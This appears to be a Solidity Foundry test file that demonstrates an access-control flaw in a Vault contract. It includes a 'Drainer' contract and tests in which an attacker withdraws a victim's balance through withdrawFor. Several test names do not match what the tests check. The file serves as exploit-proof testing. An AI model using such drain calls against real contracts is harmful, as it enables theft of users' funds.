// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Base} from "./Base.sol";
import {Vault} from "../src/Vault.sol";

contract Drainer {
    function run(Vault vault, address victim) external payable {
        vault.withdrawFor(victim, payable(address(this)));
    }

    receive() external payable {}
}

contract HonestTest is Base {
    function test_attacker_withdraws_victim_shares() public {
        vm.deal(attacker, 1 ether);
        vm.startPrank(attacker);
        vault.withdrawFor(victim, attacker);
        vm.stopPrank();
        require(attacker.balance == 11 ether);
    }

    function test_attacker_contract_with_its_own_money() public {
        vm.prank(attacker);
        Drainer drainer = new Drainer();
        vm.deal(address(drainer), 1 ether);
        vm.prank(attacker);
        drainer.run(vault, victim);
        require(address(drainer).balance == 11 ether);
    }

    function test_attacker_funded_with_a_token() public {
        dealToken(attacker, 5 ether);
        vm.prank(attacker);
        vault.withdrawFor(victim, attacker);
    }

    function test_owner_only_reads() public {
        vm.prank(owner);
        require(vault.owner() == owner);
        vm.prank(attacker);
        vault.withdrawFor(victim, attacker);
    }

    function test_owner_call_reverts() public {
        vault.withdrawFor(victim, attacker);
        vm.prank(address(0xC0FFEE));
        try vault.sweep(attacker) {
            revert("anyone can sweep");
        } catch {}
    }

    function testFuzz_withdraw(uint96 extra) public {
        vm.deal(attacker, extra);
        vm.prank(attacker);
        vault.withdrawFor(victim, attacker);
    }
}
